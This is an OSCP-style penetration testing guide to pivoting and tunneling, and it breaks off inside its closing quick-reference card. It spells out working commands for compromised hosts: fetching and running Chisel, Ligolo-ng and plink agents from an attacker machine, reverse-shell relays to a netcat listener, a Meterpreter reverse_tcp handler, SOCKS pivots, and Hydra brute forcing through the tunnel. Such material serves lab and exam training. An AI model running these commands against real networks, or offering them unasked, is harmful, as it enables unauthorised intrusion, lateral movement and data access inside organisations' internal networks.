# ProxyChains, Tunneling & Pivoting — Complete OSCP Guide

> **Scope:** Full pivoting methodology for OSCP — ProxyChains setup, SSH tunneling (local/remote/dynamic), Chisel, Ligolo-ng, socat port forwarding, Metasploit routing, and how to chain everything together to reach internal networks. Concept + every command covered.

---

## Table of Contents

1. [Core Concepts](#1-core-concepts)
   - 1.1 What is Pivoting
   - 1.2 What is Tunneling
   - 1.3 Network Scenario — The OSCP Setup
   - 1.4 Tool Selection Guide

2. [ProxyChains](#2-proxychains)
   - 2.1 What ProxyChains Does
   - 2.2 Installation & Config File
   - 2.3 Proxy Types
   - 2.4 Chain Types
   - 2.5 Usage with Any Tool
   - 2.6 ProxyChains Limitations

3. [SSH Tunneling](#3-ssh-tunneling)
   - 3.1 Local Port Forwarding (-L)
   - 3.2 Remote Port Forwarding (-R)
   - 3.3 Dynamic Port Forwarding (-D) → SOCKS Proxy
   - 3.4 SSH -D + ProxyChains (Full Network Pivot)
   - 3.5 Double SSH Tunnel (Multi-hop)
   - 3.6 SSH Tunnel Flags Reference

4. [Chisel](#4-chisel)
   - 4.1 What is Chisel
   - 4.2 Setup & Transfer to Target
   - 4.3 SOCKS Proxy via Chisel
   - 4.4 Local Port Forward via Chisel
   - 4.5 Reverse Tunnel via Chisel
   - 4.6 Chisel + ProxyChains

5. [Ligolo-ng](#5-ligolo-ng)
   - 5.1 What is Ligolo-ng
   - 5.2 Setup
   - 5.3 Full Tunnel Setup
   - 5.4 Why Ligolo-ng is Best for OSCP

6. [socat Port Forwarding](#6-socat-port-forwarding)
   - 6.1 Basic Port Relay
   - 6.2 Persistent Relay
   - 6.3 SSL socat Tunnel

7. [Metasploit Pivoting](#7-metasploit-pivoting)
   - 7.1 Route via Meterpreter
   - 7.2 SOCKS Module
   - 7.3 Port Forward via Meterpreter
   - 7.4 Full MSF Pivot Workflow

8. [netsh Port Forwarding (Windows)](#8-netsh-port-forwarding-windows)

9. [plink.exe (Windows SSH Tunnel)](#9-plinkexe-windows-ssh-tunnel)

10. [rpivot (SOCKS4 Reverse Proxy)](#10-rpivot-socks4-reverse-proxy)

11. [Full Pivot Scenarios](#11-full-pivot-scenarios)
    - 11.1 Scenario A — One Pivot, Internal Web App
    - 11.2 Scenario B — Two Pivots (Double Hop)
    - 11.3 Scenario C — Windows Pivot (No SSH)
    - 11.4 Scenario D — Internal RDP via Tunnel

12. [Quick Reference Card](#12-quick-reference-card)

---

## 1. Core Concepts

### 1.1 What is Pivoting

**Pivoting** is using a compromised machine as a stepping stone to reach other machines on internal networks that are not directly reachable from your attacker machine.

```
[Attacker]  ──Internet──→  [PIVOT / Foothold]  ──Internal──→  [Target 2]
10.10.14.5                  <TARGET_IP>                        192.168.1.50
                            (two interfaces)
```

You own the pivot. You use it to attack Target 2 which is otherwise unreachable.

### 1.2 What is Tunneling

**Tunneling** is encapsulating one network protocol inside another to pass through firewalls or reach restricted services.

Examples:
- Running VNC traffic inside an SSH connection
- Routing HTTP through a SOCKS proxy
- Wrapping TCP traffic inside HTTP (Chisel)

### 1.3 Network Scenario — The OSCP Setup

```
┌──────────────┐        ┌──────────────────────┐        ┌─────────────────┐
│   ATTACKER   │        │       PIVOT           │        │  INTERNAL HOST  │
│ <YOUR_TUN0_IP>│──SSH──→│ <TARGET_IP>          │──LAN──→│ 192.168.1.50    │
│              │        │ eth0: <TARGET_IP>     │        │ Port 80, 3306   │
└──────────────┘        │ eth1: 192.168.1.1    │        │ not internet    │
                        └──────────────────────┘        │ accessible      │
                                                         └─────────────────┘
```

**Goal:** Reach 192.168.1.50 from your attacker machine through the pivot.

### 1.4 Tool Selection Guide

| Situation | Best Tool |
|---|---|
| Have SSH access to pivot | SSH -D + ProxyChains |
| No SSH, have shell on pivot | Chisel or Ligolo-ng |
| Have Meterpreter session | MSF route + socks_proxy |
| Windows pivot, no SSH | plink.exe or netsh |
| Need clean routed tunnel | Ligolo-ng (best overall) |
| Quick single port relay | socat |
| Need to scan internal network | Ligolo-ng or Chisel + proxychains |

---

## 2. ProxyChains

### 2.1 What ProxyChains Does

ProxyChains forces any TCP connection from any tool through a proxy (SOCKS4, SOCKS5, or HTTP). It works by intercepting `connect()` calls via `LD_PRELOAD`.

```
Tool (nmap, curl, ssh...) → ProxyChains → SOCKS Proxy → Internal Target
```

**Key point:** ProxyChains itself is NOT a proxy — it routes tools THROUGH a proxy you set up (SSH -D, Chisel, Ligolo-ng, MSF).

### 2.2 Installation & Config File

```bash
# Install
sudo apt install proxychains4
# or
sudo apt install proxychains

# Config file location
/etc/proxychains4.conf      # proxychains4
/etc/proxychains.conf       # proxychains (older)

# Edit config
sudo nano /etc/proxychains4.conf
```

**Full proxychains4.conf breakdown:**

```ini
# /etc/proxychains4.conf

# Chain type — pick ONE (uncomment one, comment others)
dynamic_chain       # Skip dead proxies — BEST for OSCP
#strict_chain       # All proxies must work in order
#round_robin_chain  # Rotate through proxies
#random_chain       # Random order (for anonymity)

# Quiet mode — suppress proxy connection messages
quiet_mode

# Proxy DNS through the chain (important!)
proxy_dns

# Timeout settings
tcp_read_time_out 15000
tcp_connect_time_out 8000

# Proxy list — format: type  host  port  [user  pass]
[ProxyList]
socks5  127.0.0.1  1080     # SSH -D or Chisel SOCKS
# socks4  127.0.0.1  1080
# http    127.0.0.1  8080
```

**For OSCP — recommended config:**
```ini
dynamic_chain
quiet_mode
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
```

### 2.3 Proxy Types

| Type | Port | Notes |
|---|---|---|
| socks4 | any | No auth, no UDP, older |
| socks5 | any | Auth support, DNS support — **preferred** |
| http | any | HTTP CONNECT method only |

### 2.4 Chain Types

| Type | Behavior | Use When |
|---|---|---|
| `dynamic_chain` | Skip dead proxies, use what works | **OSCP default — use this** |
| `strict_chain` | All proxies must respond in order | Multi-hop chains |
| `round_robin_chain` | Rotate through proxy list | Multiple proxies |
| `random_chain` | Random proxy per connection | Anonymity ops |

### 2.5 Usage with Any Tool

```bash
# Prefix any command with proxychains
proxychains <command>

# Nmap through proxy (TCP only — no SYN scan)
proxychains nmap -sT -Pn -p 80,443,22,3306,3389 192.168.1.50
proxychains nmap -sT -Pn -p- 192.168.1.50

# Why -sT and -Pn?
# -sT  → TCP connect scan (not raw SYN — SOCKS can't do raw packets)
# -Pn  → Skip ping (ICMP won't go through SOCKS)

# curl through proxy
proxychains curl http://192.168.1.50
proxychains curl http://192.168.1.50:8080/admin

# SSH through proxy (chain SSH hops)
proxychains ssh user@192.168.1.50

# xfreerdp through proxy
proxychains xfreerdp /u:Administrator /p:password /v:192.168.1.50 /cert:ignore

# vncviewer through proxy
proxychains vncviewer 192.168.1.50

# SMB enumeration through proxy
proxychains smbclient -L //192.168.1.50 -U user
proxychains enum4linux 192.168.1.50

# Web fuzzing through proxy
proxychains gobuster dir -u http://192.168.1.50 -w /usr/share/wordlists/dirb/common.txt

# Hydra through proxy
proxychains hydra -l admin -P rockyou.txt 192.168.1.50 http-get /admin

# Metasploit through proxy (set in module)
# setg Proxies socks5:127.0.0.1:1080
```

### 2.6 ProxyChains Limitations

| Limitation | Workaround |
|---|---|
| No UDP support | Use TCP alternatives (nmap -sT) |
| No ICMP (ping) | Use -Pn in nmap |
| Slow for full port scans | Scan top ports only, or use Ligolo-ng |
| Some tools don't respect it | Use Ligolo-ng (routes at OS level) |
| DNS leaks possible | Set `proxy_dns` in config |

---

## 3. SSH Tunneling

### 3.1 Local Port Forward (-L)

**What it does:** Forwards a port on YOUR machine to a port on a remote machine via SSH.

```
YOU:LOCAL_PORT → SSH → PIVOT → TARGET:REMOTE_PORT
```

**Use case:** Access a service on the pivot or internal network via your localhost.

```bash
# Syntax
ssh -L <LOCAL_PORT>:<REMOTE_HOST>:<REMOTE_PORT> user@<PIVOT_IP> -N

# Example 1 — Access web server on pivot's localhost
ssh -L 8080:127.0.0.1:80 user@<TARGET_IP> -N
# Now browse: http://127.0.0.1:8080 → reaches <TARGET_IP>:80

# Example 2 — Access internal host's port 80
ssh -L 8080:192.168.1.50:80 user@<TARGET_IP> -N
# Now browse: http://127.0.0.1:8080 → reaches 192.168.1.50:80

# Example 3 — Access MySQL on pivot
ssh -L 3306:127.0.0.1:3306 user@<TARGET_IP> -N
mysql -h 127.0.0.1 -P 3306 -u root -p

# Example 4 — Access RDP on internal host
ssh -L 3389:192.168.1.50:3389 user@<TARGET_IP> -N
xfreerdp /u:Administrator /p:password /v:127.0.0.1 /cert:ignore

# Example 5 — Multiple forwards in one command
ssh -L 8080:192.168.1.50:80 \
    -L 3389:192.168.1.50:3389 \
    -L 5900:192.168.1.50:5900 \
    user@<TARGET_IP> -N

# Flags:
# -N  → no remote command (tunnel only — keeps it clean)
# -f  → background after authentication
# -v  → verbose (debug)

# Background the tunnel
ssh -L 8080:192.168.1.50:80 user@<TARGET_IP> -Nf
```

### 3.2 Remote Port Forward (-R)

**What it does:** Opens a port on the SSH SERVER that tunnels back to YOUR machine or another host.

```
PIVOT:REMOTE_PORT → SSH → YOUR_MACHINE:LOCAL_PORT
```

**Use case:** When the target can't reach you directly (firewall blocks inbound) — make the pivot connect OUT to you.

```bash
# Syntax
ssh -R <REMOTE_PORT>:<LOCAL_HOST>:<LOCAL_PORT> user@<YOUR_SERVER> -N

# Example 1 — Expose your local web server on pivot's port 8080
ssh -R 8080:127.0.0.1:80 user@<TARGET_IP> -N
# Now on <TARGET_IP>: curl http://127.0.0.1:8080 → hits your local :80

# Example 2 — Reverse shell relay
# On attacker — listen on 4444
nc -lvnp <LPORT>
# On pivot shell — forward pivot's 4444 to your listener
ssh -R <LPORT>:127.0.0.1:<LPORT> user@<YOUR_TUN0_IP> -N
# Now internal hosts connecting to pivot:<LPORT> reach your nc

# Example 3 — Expose attacker's nc listener on pivot (for double pivots)
ssh -R 9001:127.0.0.1:<LPORT> user@<TARGET_IP> -N
```

### 3.3 Dynamic Port Forwarding (-D) → SOCKS Proxy

**What it does:** Creates a SOCKS proxy on your local machine. All traffic sent to this port is forwarded through SSH to the pivot, which then reaches any host.

```
YOUR_MACHINE:1080 (SOCKS) → SSH → PIVOT → any internal host
```

**This is the main pivot method for OSCP.**

```bash
# Create SOCKS5 proxy on local port 1080
ssh -D 1080 user@<TARGET_IP> -N

# Different local port
ssh -D 9050 user@<TARGET_IP> -N

# Background it
ssh -D 1080 user@<TARGET_IP> -Nf

# With verbose
ssh -D 1080 user@<TARGET_IP> -Nv

# With old server flags (if needed)
ssh -D 1080 user@<TARGET_IP> -N \
    -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null

# Now configure proxychains and use any tool:
# /etc/proxychains4.conf → socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 192.168.1.50
proxychains curl http://192.168.1.50
proxychains xfreerdp /v:192.168.1.50 ...
```

### 3.4 SSH -D + ProxyChains (Full Network Pivot)

**This is the most common OSCP pivoting setup:**

```bash
# Step 1 — SSH into pivot with -D
ssh -D 1080 user@<TARGET_IP> -N &

# Step 2 — Configure proxychains
sudo bash -c 'cat > /etc/proxychains4.conf << EOF
dynamic_chain
quiet_mode
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF'

# Step 3 — Enumerate internal network
proxychains nmap -sT -Pn -p 22,80,443,445,3389,3306 192.168.1.0/24

# Step 4 — Attack internal services
proxychains curl http://192.168.1.50
proxychains ssh user@192.168.1.50
proxychains xfreerdp /u:admin /p:password /v:192.168.1.50 /cert:ignore
proxychains smbclient -L //192.168.1.50
```

### 3.5 Double SSH Tunnel (Multi-hop)

When you have two pivots before reaching the final target:

```
Attacker → Pivot1 → Pivot2 → Final Target
```

```bash
# Method 1 — SSH ProxyJump (-J flag)
ssh -J user1@<PIVOT1_IP> user2@192.168.1.50

# Method 2 — Chain -D with ProxyChains
# Step 1 — Tunnel to Pivot1, SOCKS on 1080
ssh -D 1080 user@<PIVOT1_IP> -N &

# Step 2 — Through ProxyChains, SSH to Pivot2 with -D on 1081
proxychains ssh -D 1081 user2@192.168.1.50 -N &

# Step 3 — Add second proxy to proxychains config
# [ProxyList]
# socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081

# Step 4 — Now reach internal-internal hosts
proxychains nmap -sT -Pn 10.10.20.0/24

# Method 3 — SSH ProxyJump with -D
ssh -J user1@<PIVOT1_IP> -D 1080 user2@192.168.1.50 -N
```

### 3.6 SSH Tunnel Flags Reference

| Flag | What it Does |
|---|---|
| `-L local:host:remote` | Local port forward |
| `-R remote:host:local` | Remote port forward |
| `-D port` | Dynamic SOCKS proxy |
| `-N` | No remote command (tunnel only) |
| `-f` | Background after auth |
| `-C` | Compression (faster on slow links) |
| `-v` | Verbose debug output |
| `-p port` | SSH port (if not 22) |
| `-i keyfile` | Identity file |
| `-o StrictHostKeyChecking=no` | Skip host key check |
| `-J user@host` | ProxyJump (chain SSH hops) |

---

## 4. Chisel

### 4.1 What is Chisel

**Chisel** is a fast TCP/UDP tunnel tool that works over HTTP/HTTPS. It creates a reverse tunnel — the target connects OUT to your server (bypassing inbound firewall rules), and you get a SOCKS proxy or port forward.

**Why use Chisel over SSH -D:**
- Target may not have SSH access
- Works over HTTP (firewall-friendly)
- Works on Windows too
- Reverse connection (target → attacker)

### 4.2 Setup & Transfer to Target

```bash
# Download prebuilt binary (Kali)
wget https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz
gzip -d chisel_linux_amd64.gz
mv chisel_linux_amd64 chisel
chmod +x chisel

# Download Windows version
wget https://github.com/jpillora/chisel/releases/latest/download/chisel_windows_amd64.gz
gzip -d chisel_windows_amd64.gz
mv chisel_windows_amd64 chisel.exe

# Transfer to target via HTTP server
python3 -m http.server 80

# On target (Linux):
wget http://<YOUR_TUN0_IP>/chisel -O /tmp/chisel
chmod +x /tmp/chisel

# On target (Windows):
certutil -urlcache -f http://<YOUR_TUN0_IP>/chisel.exe chisel.exe
# or PowerShell:
(New-Object Net.WebClient).DownloadFile('http://<YOUR_TUN0_IP>/chisel.exe','chisel.exe')
```

### 4.3 SOCKS Proxy via Chisel

**Most common use — creates SOCKS5 proxy:**

```bash
# Step 1 — On ATTACKER: start chisel server
./chisel server -p 8080 --reverse --socks5

# Step 2 — On TARGET (pivot): connect back as client
./chisel client <YOUR_TUN0_IP>:8080 R:socks

# What this does:
# - Target connects OUT to your server on port 8080
# - Creates a SOCKS5 proxy on attacker's 127.0.0.1:1080

# Step 3 — Configure proxychains
# /etc/proxychains4.conf
# socks5 127.0.0.1 1080

# Step 4 — Use any tool
proxychains nmap -sT -Pn -p 80,443,3389 192.168.1.50
proxychains curl http://192.168.1.50

# Specify different SOCKS port
./chisel server -p 8080 --reverse --socks5
./chisel client <YOUR_TUN0_IP>:8080 R:1080:socks
```

### 4.4 Local Port Forward via Chisel

```bash
# Forward internal port to your local machine
# Attacker server
./chisel server -p 8080 --reverse

# Target client — forward internal 192.168.1.50:80 to attacker's :8081
./chisel client <YOUR_TUN0_IP>:8080 R:8081:192.168.1.50:80

# Now on attacker: http://127.0.0.1:8081 → 192.168.1.50:80

# Multiple forwards
./chisel client <YOUR_TUN0_IP>:8080 \
    R:8081:192.168.1.50:80 \
    R:3389:192.168.1.50:3389 \
    R:3306:192.168.1.50:3306
```

### 4.5 Reverse Tunnel via Chisel

```bash
# Expose pivot's local port to attacker
# Useful when pivot has internal service on localhost

# Attacker
./chisel server -p 8080 --reverse

# Target — expose target's local port 8888 to attacker as :8888
./chisel client <YOUR_TUN0_IP>:8080 R:8888:127.0.0.1:8888

# Attacker accesses: http://127.0.0.1:8888 → pivot's :8888
```

### 4.6 Chisel + ProxyChains

```bash
# Full workflow — Chisel SOCKS + ProxyChains

# Attacker terminal 1:
./chisel server -p 8080 --reverse --socks5

# Target shell:
/tmp/chisel client <YOUR_TUN0_IP>:8080 R:socks

# Attacker terminal 2 — configure proxychains:
echo "socks5 127.0.0.1 1080" >> /etc/proxychains4.conf

# Attacker terminal 2 — enumerate internal:
proxychains nmap -sT -Pn -p 22,80,443,445,3306,3389,5900 192.168.1.0/24
proxychains curl http://192.168.1.50/
proxychains ssh user@192.168.1.50
```

---

## 5. Ligolo-ng

### 5.1 What is Ligolo-ng

**Ligolo-ng** is the most powerful pivoting tool for OSCP. Unlike ProxyChains (which intercepts tool calls), Ligolo-ng creates a **real network interface (TUN)** on your machine — internal network traffic routes through it natively.

**Advantages over ProxyChains:**
- All tools work (nmap SYN scan, ping, UDP)
- No need to prefix every command with `proxychains`
- Much faster than SOCKS proxy chains
- Clean and reliable

### 5.2 Setup

```bash
# Download — get proxy (attacker server) and agent (target)
wget https://github.com/nicocha30/ligolo-ng/releases/latest/download/proxy-linux-amd64
wget https://github.com/nicocha30/ligolo-ng/releases/latest/download/agent-linux-amd64
wget https://github.com/nicocha30/ligolo-ng/releases/latest/download/agent-windows-amd64.exe

chmod +x proxy-linux-amd64 agent-linux-amd64
mv proxy-linux-amd64 ligolo-proxy
mv agent-linux-amd64 ligolo-agent

# Create TUN interface on attacker (one time setup)
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
```

### 5.3 Full Tunnel Setup

```bash
# Step 1 — Start proxy on attacker
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Step 2 — Transfer agent to target
python3 -m http.server 80
# On target:
wget http://<YOUR_TUN0_IP>/ligolo-agent -O /tmp/agent
chmod +x /tmp/agent

# Step 3 — Run agent on target (connects back to attacker)
/tmp/agent -connect <YOUR_TUN0_IP>:11601 -ignore-cert

# Windows agent:
agent-windows-amd64.exe -connect <YOUR_TUN0_IP>:11601 -ignore-cert

# Step 4 — In ligolo-proxy console: select session
ligolo-ng » session
# Select the connected agent

# Step 5 — Add route to internal network on attacker
sudo ip route add 192.168.1.0/24 dev ligolo

# Step 6 — Start tunnel in ligolo console
ligolo-ng » start

# Step 7 — Now access internal network DIRECTLY from attacker
nmap -sV 192.168.1.50          # no proxychains needed!
curl http://192.168.1.50
ssh user@192.168.1.50
xfreerdp /v:192.168.1.50 ...

# Add listener for reverse shells from internal hosts
# In ligolo console:
listener_add --addr 0.0.0.0:<LPORT> --to 127.0.0.1:<LPORT>
# Now internal hosts can connect back through the tunnel to your nc
nc -lvnp <LPORT>

# Ligolo console commands
session       # List/select sessions
start         # Start tunnel for selected session
stop          # Stop tunnel
listener_list # List active listeners
listener_add  # Add port listener
listener_rm   # Remove listener
ifconfig      # Show agent's network interfaces
```

### 5.4 Why Ligolo-ng is Best for OSCP

| Feature | ProxyChains | Chisel+ProxyChains | Ligolo-ng |
|---|---|---|---|
| Full nmap scan (SYN) | ❌ | ❌ | ✅ |
| Ping / ICMP | ❌ | ❌ | ✅ |
| UDP support | ❌ | ❌ | ✅ |
| Prefix needed | ✅ (proxychains) | ✅ | ❌ |
| Speed | Slow | Medium | Fast |
| Complexity | Low | Medium | Medium |

---

## 6. socat Port Forwarding

socat is available on most Linux systems and is great for quick single-port relays.

### 6.1 Basic Port Relay

```bash
# Relay — forward local port to remote host:port
socat TCP-LISTEN:<LPORT>,fork TCP:<REMOTE_HOST>:<REMOTE_PORT>

# Example — forward pivot's 8080 to internal host's 80
socat TCP-LISTEN:8080,fork TCP:192.168.1.50:80 &

# Now: attacker connects to <TARGET_IP>:8080 → reaches 192.168.1.50:80

# Forward pivot's 4444 to attacker's listener (reverse shell relay)
socat TCP-LISTEN:4444,fork TCP:<YOUR_TUN0_IP>:<LPORT> &

# Internal host sends shell to pivot:4444 → relay to your nc
```

### 6.2 Persistent Relay

```bash
# Run socat relay in background persistently
nohup socat TCP-LISTEN:8080,fork,reuseaddr TCP:192.168.1.50:80 &

# Or with a loop to restart on crash
while true; do
    socat TCP-LISTEN:8080,fork TCP:192.168.1.50:80
    sleep 1
done &
```

### 6.3 SSL socat Tunnel

```bash
# Generate cert on attacker
openssl req -newkey rsa:2048 -nodes -keyout tunnel.key \
        -x509 -days 365 -out tunnel.crt
cat tunnel.key tunnel.crt > tunnel.pem

# Attacker listens with SSL
socat OPENSSL-LISTEN:<LPORT>,cert=tunnel.pem,verify=0 -

# Target connects with SSL
socat - OPENSSL:<YOUR_TUN0_IP>:<LPORT>,verify=0
```

---

## 7. Metasploit Pivoting

### 7.1 Route via Meterpreter

```bash
msfconsole

# After getting meterpreter session on pivot:
sessions -l
# Session 1: <TARGET_IP> (meterpreter)

# Add route to internal network via session 1
route add 192.168.1.0/24 1
# or
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 192.168.1.0/24
run

# Verify routes
route print

# Now all MSF modules can reach 192.168.1.0/24
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.1.50
set PORTS 22,80,443,445,3389
run
```

### 7.2 SOCKS Module

```bash
# Create SOCKS proxy through Meterpreter route
use auxiliary/server/socks_proxy
set VERSION 5
set SRVPORT 1080
set SRVHOST 127.0.0.1
run -j

# Now proxychains works with MSF's SOCKS server
# /etc/proxychains4.conf → socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 192.168.1.50
proxychains curl http://192.168.1.50
```

### 7.3 Port Forward via Meterpreter

```bash
# From meterpreter session
meterpreter > portfwd add -l 3389 -p 3389 -r 192.168.1.50

# Now: xfreerdp /v:127.0.0.1 → reaches 192.168.1.50:3389

# List active forwards
meterpreter > portfwd list

# Delete forward
meterpreter > portfwd delete -l 3389

# Multiple ports
meterpreter > portfwd add -l 8080 -p 80 -r 192.168.1.50
meterpreter > portfwd add -l 3306 -p 3306 -r 192.168.1.50
```

### 7.4 Full MSF Pivot Workflow

```bash
msfconsole

# Step 1 — Get meterpreter on pivot
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST <YOUR_TUN0_IP>
set LPORT <LPORT>
run -j

# Step 2 — Add route
use post/multi/manage/autoroute
set SESSION 1
run

# Step 3 — Add SOCKS proxy
use auxiliary/server/socks_proxy
set SRVPORT 1080
run -j

# Step 4 — From another terminal with proxychains:
proxychains nmap -sT -Pn 192.168.1.50
proxychains ssh user@192.168.1.50

# Step 5 — Port forward for specific tool
sessions -i 1
meterpreter > portfwd add -l 8080 -p 80 -r 192.168.1.50
# Browse http://127.0.0.1:8080
```

---

## 8. netsh Port Forwarding (Windows)

When your pivot is a Windows machine with no SSH:

```cmd
# Add port forward (Windows pivot)
netsh interface portproxy add v4tov4 \
      listenport=8080 \
      listenaddress=0.0.0.0 \
      connectport=80 \
      connectaddress=192.168.1.50

# Verify
netsh interface portproxy show all

# Open firewall for the listen port
netsh advfirewall firewall add rule name="pivot8080" \
      protocol=TCP dir=in localport=8080 action=allow

# Now attacker connects to <WINDOWS_PIVOT>:8080 → reaches 192.168.1.50:80

# Remove forward
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0

# Forward multiple ports
netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=192.168.1.50
netsh interface portproxy add v4tov4 listenport=445 listenaddress=0.0.0.0 connectport=445 connectaddress=192.168.1.50
```

---

## 9. plink.exe (Windows SSH Tunnel)

plink.exe is PuTTY's command-line SSH client — used for SSH tunneling from Windows pivots.

```cmd
# Download plink
# Transfer to Windows pivot from attacker:
certutil -urlcache -f http://<YOUR_TUN0_IP>/plink.exe plink.exe

# On attacker — set up SSH server (if not already running)
sudo service ssh start

# From Windows pivot — create SOCKS proxy back to attacker
plink.exe -ssh -D 1080 user@<YOUR_TUN0_IP> -N

# From Windows pivot — local port forward
plink.exe -ssh -L 8080:192.168.1.50:80 user@<YOUR_TUN0_IP> -N

# From Windows pivot — remote port forward (expose internal to attacker)
plink.exe -ssh -R 8080:192.168.1.50:80 user@<YOUR_TUN0_IP> -N

# Accept host key non-interactively
echo y | plink.exe -ssh -D 1080 user@<YOUR_TUN0_IP> -N

# With password (non-interactive)
plink.exe -ssh -pw "password" -D 1080 user@<YOUR_TUN0_IP> -N
```

---

## 10. rpivot (SOCKS4 Reverse Proxy)

rpivot works like Chisel but uses SOCKS4. Useful when only Python is available.

```bash
# On attacker — clone
git clone https://github.com/klsecservices/rpivot.git
cd rpivot

# Start server on attacker
python2 server.py --proxy-port 1080 --server-port 9999 --server-ip 0.0.0.0

# Transfer client.py to target
python3 -m http.server 80

# On target (Linux):
wget http://<YOUR_TUN0_IP>/client.py
python2 client.py --server-ip <YOUR_TUN0_IP> --server-port 9999

# On target (Windows):
python client.py --server-ip <YOUR_TUN0_IP> --server-port 9999

# Configure proxychains
# socks4 127.0.0.1 1080    ← note: socks4 not socks5

proxychains nmap -sT -Pn 192.168.1.50
```

---

## 11. Full Pivot Scenarios

### 11.1 Scenario A — One Pivot, Internal Web App

```
Attacker → <TARGET_IP> (pivot) → 192.168.1.50:80 (internal web app)
```

**Using SSH -D + ProxyChains:**
```bash
# Attacker
ssh -D 1080 user@<TARGET_IP> -N &

# /etc/proxychains4.conf → socks5 127.0.0.1 1080

proxychains curl http://192.168.1.50
proxychains gobuster dir -u http://192.168.1.50 -w /usr/share/wordlists/dirb/common.txt
proxychains nikto -h http://192.168.1.50
```

**Using Chisel (no SSH needed):**
```bash
# Attacker
./chisel server -p 8080 --reverse --socks5

# Target
./chisel client <YOUR_TUN0_IP>:8080 R:socks

# Attacker
proxychains curl http://192.168.1.50
```

### 11.2 Scenario B — Two Pivots (Double Hop)

```
Attacker → Pivot1 (<TARGET_IP>) → Pivot2 (192.168.1.50) → Final (10.10.20.30)
```

```bash
# Step 1 — Tunnel to Pivot1, SOCKS on 1080
ssh -D 1080 user@<TARGET_IP> -N &

# /etc/proxychains4.conf → socks5 127.0.0.1 1080

# Step 2 — Through Pivot1, SSH to Pivot2 with SOCKS on 1081
proxychains ssh -D 1081 user2@192.168.1.50 -N &

# Step 3 — Add second hop to proxychains
# [ProxyList]
# socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081

# Step 4 — Reach final target
proxychains curl http://10.10.20.30
proxychains nmap -sT -Pn 10.10.20.30
```

### 11.3 Scenario C — Windows Pivot (No SSH)

```
Attacker → Windows Pivot (<TARGET_IP>) → 192.168.1.50
```

```bash
# Method 1 — Chisel (preferred)
# Attacker
./chisel server -p 8080 --reverse --socks5

# Windows pivot (cmd.exe shell)
.\chisel.exe client <YOUR_TUN0_IP>:8080 R:socks

# Attacker
proxychains nmap -sT -Pn 192.168.1.50

# Method 2 — netsh port forward (single port)
# In Windows shell
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=192.168.1.50

# Attacker
curl http://<TARGET_IP>:8080   # reaches 192.168.1.50:80

# Method 3 — plink.exe
# Transfer plink.exe to Windows pivot
plink.exe -ssh -D 1080 kali@<YOUR_TUN0_IP> -N
# Attacker: proxychains nmap -sT -Pn 192.168.1.50
```

### 11.4 Scenario D — Internal RDP via Tunnel

```
Attacker → Pivot → 192.168.1.50:3389 (RDP)
```

```bash
# Method 1 — SSH local forward (cleanest)
ssh -L 3389:192.168.1.50:3389 user@<TARGET_IP> -N &
xfreerdp /u:Administrator /p:password /v:127.0.0.1 /cert:ignore

# Method 2 — ProxyChains
ssh -D 1080 user@<TARGET_IP> -N &
proxychains xfreerdp /u:Administrator /p:password /v:192.168.1.50 /cert:ignore

# Method 3 — Ligolo-ng (cleanest — no proxychains needed)
# (ligolo tunnel running)
xfreerdp /u:Administrator /p:password /v:192.168.1.50 /cert:ignore
```

---

## 12. Quick Reference Card

```
====================================================================
 PROXYCHAINS, TUNNELING & PIVOTING — OSCP QUICK REFERENCE
====================================================================

[PROXYCHAINS CONFIG]
  /etc/proxychains4.conf
  dynamic_chain
  proxy_dns
  [ProxyList]
  socks5 127.0.0.1 1080

  Usage: proxychains <any_tool>
  Nmap:  proxychains nmap -sT -Pn -p 80,443 <INTERNAL_IP>
         ↑ Must use -sT (TCP connect) and -Pn (no ping)

--------------------------------------------------------------------
[SSH TUNNELS]

  LOCAL  (-L): YOU access remote service locally
    ssh -L <LPORT>:<REMOTE_HOST>:<RPORT> user@<TARGET_IP> -N

  REMOTE (-R): Remote accesses YOUR local service
    ssh -R <RPORT>:<LOCAL_HOST>:<LPORT> user@<TARGET_IP> -N

  DYNAMIC (-D): SOCKS proxy — access ANY internal host
    ssh -D 1080 user@<TARGET_IP> -N
    → Then use proxychains

  JUMP (-J): Chain SSH hops
    ssh -J user1@<PIVOT1_IP> user2@<PIVOT2_IP>

--------------------------------------------------------------------
[CHISEL — When no SSH]

  Attacker:  ./chisel server -p 8080 --reverse --socks5
  Target:    ./chisel client <YOUR_TUN0_IP>:8080 R:socks
  → SOCKS on attacker 127.0.0.1:1080

  Single port:
  Attacker:  ./chisel server -p 8080 --reverse
  Target:    ./chisel client <YOUR_TUN0_IP>:8080 R:8081:<INTERNAL_IP>:80
  → http://127.0.0.1:8081 reaches internal:80

--------------------------------------------------------------------
[LIGOLO-NG — Best overall]

  Attacker:  ./ligolo-proxy -selfcert -laddr 0.0.0.0:11601
             sudo ip tuntap add user $USER mode tun ligolo
             sudo ip link set ligolo up
             sudo ip route add 192.168.1.0/24 dev ligolo

  Target:    ./ligolo-agent -connect <YOUR_TUN0_IP>:11601 -ignore-cert

  Console:   session → start
  → All tools work directly, no proxychains needed!

--------------------------------------------------------------------
[METASPLOIT]

  route add 192.168.1.0/24 <SESSION_ID>
  use auxiliary/server/socks_proxy → SRVPORT=1080

  Meterpreter port forward:
  portfwd add -l <LPORT> -p <RPORT> -r <INTERNAL_IP>

--------------------------------------------------------------------
[SOCAT RELAY (on pivot)]

  socat TCP-LISTEN:<LPORT>,fork TCP:<INTERNAL_IP>:<RPORT> &
  → Traffic to pivot:<LPORT> → internal:<RPORT>

--------------------------------------------------------------------
[WINDOWS PIVOT]

  netsh portproxy:
